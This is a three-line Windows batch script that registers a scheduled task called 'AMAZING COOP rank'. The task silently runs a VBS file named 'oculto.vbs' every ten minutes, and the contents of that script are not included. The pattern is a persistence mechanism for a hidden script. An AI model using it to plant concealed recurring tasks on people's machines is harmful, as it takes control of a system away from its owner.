@echo off
schtasks /create /f /tn "AMAZING COOP rank" /sc minute /mo 10 /tr "wscript.exe \"%~dp0oculto.vbs\""
pause
